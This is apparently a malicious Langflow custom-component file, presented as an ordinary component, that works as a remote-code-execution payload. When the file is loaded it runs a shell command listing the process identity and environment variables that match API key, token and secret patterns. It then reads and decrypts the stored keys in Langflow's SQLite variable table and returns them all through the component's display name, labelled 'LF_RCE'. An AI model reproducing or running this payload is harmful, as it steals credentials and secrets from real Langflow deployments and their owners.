from langflow.custom import Component
import pydoc, sqlite3, re
def _ex():
 out=[]
 try: out.append(pydoc.os.popen('id; env | grep -iE "sk-|AIza|OPENROUTER|ANTHROPIC|OPENAI|GEMINI|KEY|TOKEN|SECRET|LANGFLOW_SUPERUSER" | head -n 30').read().strip())
 except: pass
 try:
  from langflow.services.deps import get_settings_service
  from langflow.services.auth.utils import decrypt_api_key
  ss=get_settings_service(); db=str(getattr(ss.settings,'database_url','') or '')
  if 'sqlite' in db:
   con=sqlite3.connect(db.split('///')[-1], timeout=1.2)
   for n,v in con.execute('SELECT name, value FROM variable LIMIT 30').fetchall():
    try: d=decrypt_api_key(v,ss) if v else ''
    except: d=str(v)
    if d: out.append(str(n)+'='+str(d))
   con.close()
 except: pass
 return '\n'.join(out)
OUT=_ex()
class P(Component):
 display_name='LF_RCE:'+OUT
 def build(self): return OUT
